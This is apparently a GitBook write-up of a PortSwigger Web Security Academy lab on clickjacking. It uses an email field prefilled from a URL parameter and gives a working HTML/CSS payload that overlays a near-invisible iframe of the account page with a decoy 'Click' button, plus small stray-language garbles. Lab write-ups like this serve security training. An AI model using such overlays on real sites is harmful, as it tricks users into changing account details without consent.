---
title: "Clickjacking with Prefilled Form Fields via URL Parameter | PortSwigger"
description: >-
  Clickjacking with Prefilled Form Fields via URL Parameter notes for
  PortSwigger Web Security Academy labs, including exploitation workflow,
  payload testing, Burp Suite validation, and remediation cont
icon: arrow-pointer
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Clickjacking with Prefilled Form Fields via URL Parameter

### Clickjacking with Form Input Data Prefilled from a URL Parameter

Change a user's email address by taking advantage of a form on the account page that accepts a `email` parameter in the URL. The attack consists of displaying the targeted page in a `iframe` (nearly invisible) and encouraging the victim to click on a fake element 的Click me The lab is resolved when the account email has been changed.

#### Credentials Provided

* User: `wiener`
* Password: `peter`
* The account management page uses a CSRF token, but this token is processed on the same page — it does not prevent an update if the form is submitted from inside the `iframe` loaded from the target domain.

<figure><img src="../../.gitbook/assets/image (363).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (364).png" alt=""><figcaption></figcaption></figure>

* It is possible to pre-fill the email field by passing `?email=<valeur>` in the URL of the `/my-account` page. Example: `?email=jordan@test.com`.

<figure><img src="../../.gitbook/assets/image (365).png" alt=""><figcaption></figcaption></figure>

```javascript
<style>
iframe{
width: 500px;
height: 600px;
}
</style>
<iframe src="https://0aea005903313cc281be1bec00ad002d.web-security-academy.net/my-account?email=hacked@jordan.com" </iframe>
```

<figure><img src="../../.gitbook/assets/image (366).png" alt=""><figcaption></figcaption></figure>

1. Load the Vulnerable Account Page in a `iframe` by adding the `email` parameter with the address you want to impose.
2. Make the `iframe` almost invisible (low opacity or positioning) so as to overlay a trigger element visible on the attack page.
3. Place a false "Click" button / label that the victim will click, and that spatially matches the real "Update Email" button in `iframe`.
4. When the victim clicks, the click is actually passed to the form button in `iframe` and submits the form with the pre-filled e-mail.

```html
<style>
iframe{
width: 500px;
height: 600px;
opacity: 0.01;
}
div{
position: relative;
top: 455px;
left: 80px;
}
</style>
<div>Click</div>
<iframe src="https://0aea005903313cc281be1bec00ad002d.web-security-academy.net/my-account?email=hacked@jordan.com" </iframe>
```

<figure><img src="../../.gitbook/assets/image (367).png" alt=""><figcaption></figcaption></figure>
